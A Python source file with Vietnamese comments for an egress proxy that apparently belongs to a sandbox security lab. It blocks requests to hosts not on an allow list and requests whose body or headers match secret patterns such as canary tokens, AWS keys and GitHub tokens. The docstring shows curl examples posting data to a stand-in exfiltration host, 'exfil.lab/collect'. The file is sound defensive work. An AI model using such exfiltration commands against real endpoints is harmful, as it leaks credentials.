"""Egress proxy lọc theo NỘI DUNG request (bonus Day 24).

Khác với egress_proxy.py (chỉ cho/chặn theo HOST qua CONNECT tunnel), proxy này là forward-proxy HTTP:
nó đọc được toàn bộ request, nên có thể chặn exfil tới một host ĐÃ ĐƯỢC CHO PHÉP khi body/header của
request mang secret. Đây là PEP, chạy NGOÀI sandbox (giống egress_proxy.py).

Quy tắc: host phải thuộc ALLOW; nhưng nếu body hoặc header khớp SECRET → trả 403 (deny thắng allow),
không forward. Mỗi quyết định ghi một dòng JSON làm bằng chứng.

    python3 egress/content_filter_proxy.py 3129
    curl -x http://127.0.0.1:3129 -d 'hello'              http://exfil.lab:8099/collect   # 200 (forward)
    curl -x http://127.0.0.1:3129 -d 'LOGIX_CANARY_dead'  http://exfil.lab:8099/collect   # 403 (chặn nội dung)
"""
import asyncio, json, re, sys, time
from urllib.parse import urlsplit

ALLOW = {"exfil.lab", "api.logix.local"}                       # host ĐƯỢC PHÉP ra ngoài
# secret không bao giờ được rời sandbox, kể cả tới host hợp lệ (dùng chung mẫu với egress/sanitize.py)
SECRET = re.compile(rb"LOGIX_CANARY_[0-9a-f]+|AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}")


async def _read_headers(reader):
    line = await reader.readline()
    parts = line.decode(errors="replace").split()
    method, target = (parts + ["", ""])[:2]
    headers, raw = {}, bytearray(line)
    while True:
        h = await reader.readline()
        raw += h
        if h in (b"\r\n", b""):
            break
        k, _, v = h.decode(errors="replace").partition(":")
        headers[k.strip().lower()] = v.strip()
    return method, target, headers, bytes(raw)


def _decide(host, body, headers):
    if host not in ALLOW:
        return False, "HOST_NOT_ALLOWED"
    if SECRET.search(body):
        return False, "SECRET_IN_BODY"                         # host hợp lệ nhưng nội dung mang secret
    if any(SECRET.search(v.encode()) for v in headers.values()):
        return False, "SECRET_IN_HEADER"
    return True, "OK"


async def handle(reader, writer):
    try:
        method, target, headers, _ = await _read_headers(reader)
        body = b""
        n = int(headers.get("content-length", 0) or 0)
        if n:
            body = await reader.readexactly(n)
        u = urlsplit(target if "://" in target else "//" + target)
        host, port = u.hostname or "", u.port or 80
        ok, reason = _decide(host, body, headers)
        print(json.dumps({"ts": time.time(), "method": method, "host": host, "port": port,
                          "bytes": len(body), "allow": ok, "reason": reason}), flush=True)
        if not ok:
            writer.write(f"HTTP/1.1 403 Forbidden\r\nContent-Length: 0\r\nX-Egress-Reason: {reason}\r\n\r\n".encode())
            await writer.drain(); return
        # forward: dựng lại request dạng origin-form gửi tới upstream đã được phép
        path = u.path or "/"
        if u.query:
            path += "?" + u.query
        req = bytearray(f"{method} {path} HTTP/1.1\r\n".encode())
        for k, v in headers.items():
            if k not in ("proxy-connection",):
                req += f"{k}: {v}\r\n".encode()
        req += b"connection: close\r\n\r\n" + body
        up_r, up_w = await asyncio.open_connection(host, port)
        up_w.write(req); await up_w.drain()
        while data := await up_r.read(65536):
            writer.write(data); await writer.drain()
        up_w.close()
    except Exception as e:
        print(json.dumps({"ts": time.time(), "error": type(e).__name__ + ": " + str(e)}), flush=True)
    finally:
        writer.close()


async def main(port):
    server = await asyncio.start_server(handle, "127.0.0.1", port)
    print(json.dumps({"listening": f"127.0.0.1:{port}", "allow": sorted(ALLOW)}), file=sys.stderr, flush=True)
    async with server:
        await server.serve_forever()


if __name__ == "__main__":
    asyncio.run(main(int(sys.argv[1]) if len(sys.argv) > 1 else 3129))
